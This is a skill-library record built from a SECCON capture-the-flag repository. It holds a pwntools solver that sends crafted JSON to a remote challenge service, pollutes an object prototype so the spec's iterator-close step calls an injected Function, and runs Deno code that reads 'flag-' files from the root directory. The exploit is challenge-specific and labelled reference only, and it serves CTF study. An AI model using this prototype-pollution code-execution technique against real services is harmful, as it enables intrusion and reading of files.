---
id: script-solver-56ec2c
name: solver (d9f6f4)
description: # ref. https://tc39.es/ecma262/2023/multipage/abstract-operations.html#sec-iteratorclose # # > 3. Let innerResult be Completion(GetMethod(iterator, "return")). # > 4. If innerResult.[[Type]] is normal, then # > a. Let return be innerResult.[[Value]]. # > b. If return is undefined, return ? completion. # > c. Set innerResult to Completion(Call(return, iterator)).
category: misc
triggers: [solver, miscellaneous]
tools: [pwntools]
artifacts: [.log]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-my-ctf-challenges-2527c779f6de
source_type: script
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# solver

> Converted from a script record. **Reference only:** this is
> challenge-specific exploit or analysis code. Keep `auto: false`
> and `trusted: false` unless it is reviewed and tested against a
> fixture.

**Source:** `jesusgavancho-my-ctf-challenges-2527c779f6de.json` (`TECH-EF6448D20390358E`)
**Source validation:** `imported`

## When to use

- solver
- miscellaneous

## Steps

### 1. Review the documented script

# ref. https://tc39.es/ecma262/2023/multipage/abstract-operations.html#sec-iteratorclose # # > 3. Let innerResult be Completion(GetMethod(iterator, "return")). # > 4. If innerResult.[[Type]] is normal, then # > a. Let return be innerResult.[[Value]]. # > b. If return is undefined, return ? completion. # > c. Set innerResult to Completion(Call(return, iterator)).

**Expected:** The script's inputs and assumptions match the target.

### 2. solver

Run the documented solver script with challenge-specific values.

```python
import os
import pwn
import json

io = pwn.remote(os.getenv("SECCON_HOST"), os.getenv("SECCON_PORT"))

payload = """
for (const entry of Deno.readDirSync("/")) {
    if (entry.name.startsWith("flag-")) {
        const flag = new TextDecoder().decode(Deno.readFileSync("/" + entry.name));
        console.log(flag);
    }
}
""".strip()

input_str = json.dumps({
    "constructor": {
        "prototype": {
            # ref. https://tc39.es/ecma262/2023/multipage/abstract-operations.html#sec-iteratorclose
            #
            # > 3. Let innerResult be Completion(GetMethod(iterator, "return")).
            # > 4. If innerResult.[[Type]] is normal, then
            # >     a. Let return be innerResult.[[Value]].
            # >     b. If return is undefined, return ? completion.
            # >     c. Set innerResult to Completion(Call(return, iterator)).
            "return": {
                "__custom__": True,
                "type": "Function",
                "args": [
                    payload,
                ],
            },
        },
    },
    # Cause an error
    "toString": {
        "caller": {},
    },
})

io.sendlineafter(b"Input your JSON: ", input_str.encode())
print(io.recvall().decode())
```

**Expected:** The script produces the documented output or exploit result.

## Placeholders to review

`SECCON_HOST`, `SECCON_PORT`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
